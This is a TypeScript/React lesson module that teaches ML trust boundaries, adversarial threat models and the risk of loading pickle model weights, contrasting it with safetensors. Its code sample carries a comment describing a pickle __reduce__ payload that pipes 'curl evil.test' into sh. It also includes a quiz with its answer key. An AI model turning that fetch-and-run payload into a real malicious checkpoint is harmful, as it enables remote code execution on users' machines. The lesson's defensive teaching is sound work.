import type { Topic } from '@/types/content';
import { Callout } from '@/components/Callout';
import {
  BitField,
  CheckQuestion,
  CodeWalkthrough,
  Derivation,
  Fragment,
  MathFormula,
} from '@/primitives';

const PICKLE_VS_SAFETENSORS_CODE = `# 1. DANGEROUS: PyTorch .pt / .bin pickle checkpoint RCE
import torch
# Attacker crafts payload with __reduce__ returning (os.system, ("curl evil.test|sh",))
model = torch.load("untrusted_finetune.pt", weights_only=False)  # EXECUTES BEFORE RETURN!

# 2. PARTIAL MITIGATION: Restrict pickle unpickler opcodes (PyTorch >= 2.6 default True)
state = torch.load("model.pt", weights_only=True)  # Blocks arbitrary GLOBAL/REDUCE gadgets

# 3. STRUCTURAL SOTA: HuggingFace safetensors (Zero Executable Opcodes + mmap)
from safetensors.torch import load_file
# Header contains ONLY JSON dtype/shape/data_offsets + raw contiguous IEEE/BF16 bytes:
weights = load_file("model.safetensors", device="cpu")`;

function MlAgentTrustBoundarySvg() {
  return (
    <svg
      viewBox="0 0 840 330"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="Comparison of classical deterministic software trust boundaries versus Machine Learning and Agentic LLM boundaries where untrusted pixels, RAG chunks, and MCP outputs enter the same matrix multiplication and attention stream as privileged weights and system prompts"
    >
      <defs>
        <marker id="ml-tb-ok" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--ok)" />
        </marker>
        <marker id="ml-tb-danger" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--danger)" />
        </marker>
      </defs>

      <rect x="10" y="8" width="820" height="142" rx="10" fill="var(--bg-elevated)" stroke="var(--ok-border)" strokeWidth="1.5" />
      <text x="26" y="30" fontSize="11.4" fontWeight="700" fill="var(--ok)">
        A. Classical Software Boundary (Ch 6–7): Hard Syntactic Separation Between Code &amp; Data
      </text>

      <rect x="24" y="46" width="244" height="86" rx="8" fill="var(--accent-soft)" stroke="var(--accent)" strokeWidth="1.4" />
      <text x="146" y="68" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--accent)">
        Fixed Control AST / SQL Plan
      </text>
      <text x="146" y="87" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--text)">
        SELECT * FROM users WHERE id=$1
      </text>
      <text x="146" y="108" textAnchor="middle" fontSize="8.7" fill="var(--text-secondary)">
        Grammar compiled before data binds
      </text>

      <line x1="268" y1="89" x2="312" y2="89" stroke="var(--ok)" strokeWidth="2.2" markerEnd="url(#ml-tb-ok)" />

      <rect x="316" y="46" width="232" height="86" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.4" />
      <text x="432" y="68" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--warn)">
        Passive Bound Scalar ($1)
      </text>
      <text x="432" y="87" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--text)">
        &quot;1 OR 1=1&quot; (inert bytes)
      </text>
      <text x="432" y="108" textAnchor="middle" fontSize="8.7" fill="var(--text-secondary)">
        Hardware/parser never executes $1
      </text>

      <line x1="548" y1="89" x2="592" y2="89" stroke="var(--ok)" strokeWidth="2.2" markerEnd="url(#ml-tb-ok)" />

      <rect x="596" y="46" width="220" height="86" rx="8" fill="var(--ok-soft)" stroke="var(--ok)" strokeWidth="1.4" />
      <text x="706" y="68" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--ok)">
        Deterministic Non-Interference
      </text>
      <text x="706" y="87" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--ok)">
        Data cannot steer control flow
      </text>
      <text x="706" y="108" textAnchor="middle" fontSize="8.7" fill="var(--text-secondary)">
        Clean trust boundary
      </text>

      <rect x="10" y="168" width="820" height="154" rx="10" fill="var(--bg-elevated)" stroke="var(--danger-border)" strokeWidth="1.5" />
      <text x="26" y="190" fontSize="11.4" fontWeight="700" fill="var(--danger)">
        B. ML &amp; Agentic Boundary: Untrusted Inputs Collide With Privileged Weights &amp; Tool Control
      </text>

      <rect x="24" y="206" width="222" height="100" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.4" />
      <text x="135" y="227" textAnchor="middle" fontSize="10" fontWeight="700" fill="var(--warn)">
        Untrusted External Inputs
      </text>
      <text x="135" y="246" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        Adversarial pixels (x + delta)
      </text>
      <text x="135" y="264" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        RAG chunks · MCP tool stdout
      </text>
      <text x="135" y="282" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--danger)">
        Untrusted .pt pickle weights
      </text>

      <line x1="246" y1="256" x2="286" y2="256" stroke="var(--danger)" strokeWidth="2.2" markerEnd="url(#ml-tb-danger)" />

      <rect x="290" y="206" width="268" height="100" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.5" />
      <text x="424" y="227" textAnchor="middle" fontSize="10" fontWeight="700" fill="var(--danger)">
        Shared Tensor / Attention Plane
      </text>
      <text x="424" y="246" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        [System] + [User] + [RAG/MCP]
      </text>
      <text x="424" y="264" textAnchor="middle" fontSize="8.8" fill="var(--text-secondary)">
        Transformer weights attend over
      </text>
      <text x="424" y="282" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--danger)">
        all tokens with NO privilege bit!
      </text>

      <line x1="558" y1="256" x2="598" y2="256" stroke="var(--danger)" strokeWidth="2.2" markerEnd="url(#ml-tb-danger)" />

      <rect x="602" y="206" width="214" height="100" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.4" />
      <text x="709" y="227" textAnchor="middle" fontSize="10" fontWeight="700" fill="var(--danger)">
        Privileged Actions &amp; Weights
      </text>
      <text x="709" y="246" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        MCP OAuth tools / shell / DB
      </text>
      <text x="709" y="264" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        Memorized PII / model IP
      </text>
      <text x="709" y="282" textAnchor="middle" fontSize="8.6" fill="var(--text-secondary)">
        Data plane steers control plane
      </text>
    </svg>
  );
}

export const mlThreatModelAndSupplyChainTopic: Topic = {
  id: 'ml-threat-model-and-supply-chain',
  number: '12.1',
  title: 'ML Trust Boundaries, Adversarial Threat Models & Model Supply Chain',
  summary:
    'Understand why neural networks collapse syntactic trust boundaries, formalize FGSM/PGD evasion, extraction, membership inference, and poisoning, and eliminate model-weight pickle RCE with safetensors.',
  status: 'ready',
  sections: [
    {
      id: 'ml-boundaries-formal-threats-and-safetensors',
      number: '12.1.1',
      title: 'ML Trust Boundaries, Formal Threat Models & Weight Supply Chain (pickle vs. safetensors)',
      depth: 'concept',
      summary:
        'Connect first-principles linear/attention intuition to NIST AI 100-2 adversarial threat models and binary weight-format security.',
      prerequisites: ['7.2.1', '10.2.1'],
      terms: [
        'FGSM / PGD Adversarial Evasion',
        'Model Extraction',
        'Membership Inference',
        'Data & Weight Poisoning',
        'pickle __reduce__ RCE',
        'safetensors',
      ],
      slides: [
        {
          id: 'ml-and-agent-trust-boundaries',
          title: 'ML & Agent Trust Boundaries: Why Weights, Pixels & Tokens Collide',
          subtitle: 'Unlike SQL or typed ASTs, neural classifiers and LLMs evaluate untrusted inputs on the same numeric plane as instructions',
          tag: '12.1 · Concept · ML Trust Boundaries',
          fragments: 1,
          takeaway:
            'Neural models lack hardware or syntactic privilege bits between instructions, weights, and untrusted inputs—allowing small continuous perturbations or injected tokens to steer privileged outputs.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.85rem' }}>
              <Fragment index={0}>
                <MlAgentTrustBoundarySvg />
              </Fragment>
              <Fragment index={1}>
                <Callout kind="invariant" title="Small Worked Linear Intuition (Why Tiny Perturbations Flip Decisions)">
                  Suppose a malware classifier scores a 4-feature vector <MathFormula tex="x = (1, 1, 1, 1)" /> using weights <MathFormula tex="w = (+2, +2, +2, -5)" /> and bias <MathFormula tex="b = 0" />, yielding benign score <MathFormula tex="w \cdot x = +1 > 0" />. If an attacker shifts every feature by just <MathFormula tex="\varepsilon = 0.25" /> opposite to <MathFormula tex="\operatorname{sign}(w)" />, then <MathFormula tex="x' = (0.75, 0.75, 0.75, 1.25)" /> drops <MathFormula tex="w \cdot x' = -1.75 < 0" />! High-dimensional models (<MathFormula tex="d \gg 10^3" />) amplify <MathFormula tex="\|\delta\|_\infty = \varepsilon" /> by <MathFormula tex="d \cdot \varepsilon" /> across features (Goodfellow et al., 2015).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                In Chapter 7, SQL injection and deserialization were solved by enforcing a strict grammar separation between AST structure and inert data. In <strong>Machine Learning (ML)</strong> and <strong>Large Language Models (LLMs)</strong>, every input—an image pixel array, a retrieved <strong>Retrieval-Augmented Generation (RAG)</strong> document, or an external <strong>Model Context Protocol (MCP)</strong> tool output—is mapped into continuous floating-point vectors and multiplied directly against model weights. That means the model itself cannot be your security boundary; security must live in the surrounding architecture.
              </p>
            </div>
          ),
          references: [
            {
              label: 'Explaining and Harnessing Adversarial Examples',
              authors: 'I. J. Goodfellow, J. Shlens, C. Szegedy',
              venue: 'ICLR',
              year: 2015,
            },
          ],
        },
        {
          id: 'formal-ml-threat-taxonomy',
          title: 'Formal ML Threat Model: FGSM/PGD, Extraction, Membership Inference & Poisoning',
          subtitle: 'Mathematical threat formulations across inference integrity, weight confidentiality, training privacy, and data supply chains',
          tag: '12.1 · Foundations · Adversarial ML',
          fragments: 1,
          takeaway:
            'Adversarial ML splits into four mathematically distinct threat classes: norm-bounded evasion (FGSM/PGD), oracle distillation (Extraction), training-set leakage (Membership Inference), and corpus/weight Poisoning.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.85rem' }}>
              <Fragment index={0}>
                <Derivation
                  title="Formal Adversarial Machine Learning Threat Formulations (NIST AI 100-2)"
                  revealAllByDefault={false}
                  steps={[
                    {
                      label: '1. Evasion: Single-Step FGSM vs. Iterative PGD (Madry et al. 2018)',
                      tex: 'x_{\\text{FGSM}} = x + \\varepsilon\\operatorname{sign}(\\nabla_x \\mathcal{L}); \\qquad x^{(t+1)} = \\Pi_{\\mathcal{B}_p(x,\\varepsilon)}\\!\\left(x^{(t)} + \\alpha\\operatorname{sign}(\\nabla_x \\mathcal{L}(f_\\theta(x^{(t)}), y))\\right)',
                      note: 'Fast Gradient Sign Method (FGSM) takes one step of size ε; Projected Gradient Descent (PGD) iterates small steps α while projecting back onto the ℓ_p ball of radius ε.',
                    },
                    {
                      label: '2. Model Extraction (Stealing Proprietary Weights / Boundaries)',
                      tex: '\\hat{\\theta} = \\arg\\min_{\\theta} \\sum_{i=1}^{q} \\mathcal{L}\\!\\left(f_\\theta(x_i),\\, \\mathcal{O}(x_i)\\right)',
                      note: 'Querying black-box oracle O(x_i) across q strategic inputs reconstructs a high-fidelity surrogate f_{θ̂}, enabling IP theft and transferable offline evasion.',
                    },
                    {
                      label: '3. Membership Inference & Differential Privacy Bound',
                      tex: '\\mathcal{A}(x,\\, \\ell(f_\\theta(x), y)) \\to \\Pr[x \\in \\mathcal{D}_{\\text{train}}]; \\qquad \\text{DP: } \\Pr[\\mathcal{M}(\\mathcal{D})\\in S] \\le e^{\\varepsilon}\\Pr[\\mathcal{M}(\\mathcal{D}\\prime)\\in S] + \\delta',
                      note: 'Models achieve lower loss on memorized training samples; (ε, δ)-Differential Privacy (DP-SGD) bounds an attacker’s membership advantage mathematically.',
                    },
                    {
                      label: '4. Data, Weight & RAG Poisoning (Integrity Violation)',
                      tex: '\\mathcal{D}\\prime = \\mathcal{D} \\cup \\mathcal{D}_{\\text{poison}} \\implies f_{\\theta\\prime}(x \\oplus \\tau) = y_{\\text{target}}',
                      note: 'Injecting poisoned training pairs, LoRA weights, or RAG documents implants sleeper backdoor triggers τ activated only on attacker inputs.',
                    },
                  ]}
                />
              </Fragment>
              <Fragment index={1}>
                <Callout kind="research" title="Why Adversarial Training & DP Have Real Utility Costs">
                  <strong>PGD Adversarial Training</strong> (Madry et al., 2018) solves a min-max saddle point <MathFormula tex="\min_\theta \mathbb{E}[\max_{\|\delta\|_p \le \varepsilon} \mathcal{L}(f_\theta(x+\delta), y)]" />, which improves robustness within <MathFormula tex="\varepsilon" /> at a 3–10x training compute cost and slightly lower clean accuracy. Similarly, strict <strong>DP-SGD</strong> clipping and Gaussian noise preserve privacy for rare records while degrading performance on long-tail tasks.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Notice how each threat aligns with a classic CIA/privacy goal: <strong>Evasion</strong> violates inference integrity at test time; <strong>Model Extraction</strong> violates model IP confidentiality (mitigated via logit truncation, query rate-limiting, and behavioral watermarking); <strong>Membership Inference</strong> violates individual training-data privacy (critical in healthcare/code models); <strong>Poisoning</strong> violates training/retrieval supply-chain integrity.
              </p>
            </div>
          ),
          references: [
            {
              label: 'Towards Deep Learning Models Resistant to Adversarial Attacks (PGD)',
              authors: 'A. Madry, A. Makelov, L. Schmidt, D. Tsipras, A. Vladu',
              venue: 'ICLR',
              year: 2018,
            },
            {
              label: 'NIST AI 100-2 E2025 — Adversarial Machine Learning: A Taxonomy and Terminology',
              authors: 'A. Vassilev, A. Oprea, A. Fordyce, H. Anderson',
              venue: 'NIST',
              year: 2025,
            },
          ],
        },
        {
          id: 'pickle-torch-load-vs-safetensors',
          title: 'Model Weight Supply Chain: pickle / torch.load RCE vs. safetensors',
          subtitle: 'Inspecting the binary header layout that turned HuggingFace .bin/.pt downloads into Remote Code Execution',
          tag: '12.1 · Internals · Weight Formats',
          fragments: 1,
          takeaway:
            'PyTorch .pt/.bin files execute arbitrary Python pickle bytecode on load unless restricted; safetensors eliminates the VM entirely with a declarative JSON header and raw byte-offset tensor slices.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.85rem' }}>
              <Fragment index={0}>
                <BitField
                  title="HuggingFace safetensors Binary Layout (Zero Executable Bytecode)"
                  wordWidthLabel="Little-Endian File Frame"
                  defaultSelectedId="json-hdr"
                  segments={[
                    {
                      id: 'hdr-len',
                      bits: 'Bytes 0..7',
                      name: 'N (uint64 LE)',
                      value: '8 bytes',
                      widthWeight: 1.1,
                      tone: 'accent',
                      description:
                        'Unsigned 64-bit integer specifying exact byte length N of the UTF-8 JSON metadata header (capped to prevent OOM DoS).',
                      hardwareEffect:
                        'Reader parses N bytes directly without invoking any bytecode VM or Python object constructor.',
                    },
                    {
                      id: 'json-hdr',
                      bits: 'Bytes 8..8+N-1',
                      name: 'UTF-8 JSON Header',
                      value: '{"w":{"dtype":"BF16","shape":[4096,4096],"data_offsets":[0,33554432]}}',
                      widthWeight: 2.8,
                      tone: 'ok',
                      description:
                        'Declarative map from tensor names to dtype, shape, and non-overlapping [begin, end) offsets inside the payload region.',
                      hardwareEffect:
                        'Loader verifies bounds and non-overlapping offsets strictly before mapping tensors; zero class tags or __reduce__ hooks.',
                    },
                    {
                      id: 'raw-data',
                      bits: 'Bytes 8+N..EOF',
                      name: 'Contiguous Raw Tensor Buffer',
                      value: 'Raw IEEE-754 / BF16 / FP8 bytes',
                      widthWeight: 2.3,
                      tone: 'teal',
                      description:
                        'Pure numerical weight arrays packed contiguously—never parsed as instructions or Python objects.',
                      hardwareEffect:
                        'Supports instant zero-copy mmap() straight into host RAM / GPU DMA without deserialization overhead.',
                    },
                  ]}
                />
              </Fragment>
              <Fragment index={1}>
                <CodeWalkthrough
                  title="Eliminating Weight-Load RCE in Production ML Pipelines"
                  filename="load_weights.py"
                  language="python"
                  code={PICKLE_VS_SAFETENSORS_CODE}
                  steps={[
                    {
                      title: 'Legacy PyTorch .pt/.bin Pickle Execution Trap',
                      lines: [1, 2, 3, 4],
                      tag: 'RCE SINK',
                      explanation:
                        'Connecting directly back to Chapter 7: torch.load(..., weights_only=False) invokes Python pickle, executing any __reduce__ payload inside untrusted HuggingFace or S3 checkpoints.',
                    },
                    {
                      title: 'Restricted Unpickler Guard (weights_only=True)',
                      lines: [6, 7],
                      tag: 'DEFENSE-IN-DEPTH',
                      explanation:
                        'PyTorch 2.6 flipped weights_only=True to the default, restricting pickle opcodes to a tight allowlist of tensor storage primitives.',
                    },
                    {
                      title: 'Structural Cure: safetensors + Cryptographic Provenance',
                      lines: [9, 10, 11, 12],
                      tag: 'SOTA FORMAT',
                      explanation:
                        'safetensors stores zero executable code and validates offsets strictly, pairing cleanly with Chapter 10 Sigstore/SLSA digest pinning before mounting weights onto GPU fleets.',
                    },
                  ]}
                />
              </Fragment>
            </div>
          ),
          notes: (
            <div>
              <p>
                Real-world ML hubs (HuggingFace, PyTorch Hub, Civitai) suffered repeated waves of malicious pickle checkpoints embedded inside community fine-tunes and LoRA adapters. Even when scanning pickles statically (e.g., <code>picklescan</code>), obfuscated imports or novel stdlib gadgets can evade blocklists. Always standardize enterprise model registries on <code>safetensors</code> (or GGUF with strict bounds validation) and verify SHA-256 / Sigstore attestations prior to loading.
              </p>
            </div>
          ),
          references: [
            {
              label: 'Safetensors: Simple, Safe Way to Store and Distribute Tensors',
              venue: 'HuggingFace Open Source',
              year: 2023,
            },
          ],
        },
        {
          id: 'check-sec-10-1',
          title: 'Retrieval Check · ML Threat Models & Model Supply Chain',
          subtitle: 'Identify why pickle checkpoints execute code and how safetensors structurally removes the gadget sink',
          tag: 'Check · Section 12.1',
          takeaway:
            'safetensors stores only JSON shape/dtype/offset metadata and contiguous tensor bytes, eliminating Python pickle’s bytecode VM from model loading.',
          visual: (
            <CheckQuestion
              scenario="An ML platform team serves community fine-tuned LoRA weights on GPU inference pods. To check safety, a pre-load script loads each .pt file via torch.load(path, weights_only=False) and verifies that the returned dictionary keys match expected layer names."
              prompt="Why does inspecting the returned dictionary keys fail to stop malicious checkpoints, and what resolves the vulnerability?"
              options={[
                {
                  id: 'a',
                  label: 'pickle executes __reduce__ during torch.load before returning; migrate to safetensors.',
                },
                {
                  id: 'b',
                  label: 'PyTorch dictionary keys are encrypted with AES-GCM until the first GPU forward pass.',
                },
                {
                  id: 'c',
                  label: 'Applying FGSM adversarial training to the weights strips Python opcodes automatically.',
                },
                {
                  id: 'd',
                  label: 'Wrapping the .pt file in a ZIP archive disables Python __reduce__ resolution.',
                },
              ]}
              correctId="a"
              explanation="Just like Java ObjectInputStream in Chapter 7, Python's pickle VM evaluates GLOBAL and REDUCE opcodes while reconstructing the object graph inside torch.load(..., weights_only=False)—before any post-load key check executes. Enforcing safetensors (or weights_only=True where legacy .pt is unavoidable) removes arbitrary object construction."
            />
          ),
          notes: (
            <div>
              <p>
                Notice Option D is backward: standard PyTorch <code>.pt</code> files are already ZIP archives wrapping a <code>data.pkl</code> pickle stream!
              </p>
            </div>
          ),
        },
      ],
    },
  ],
};
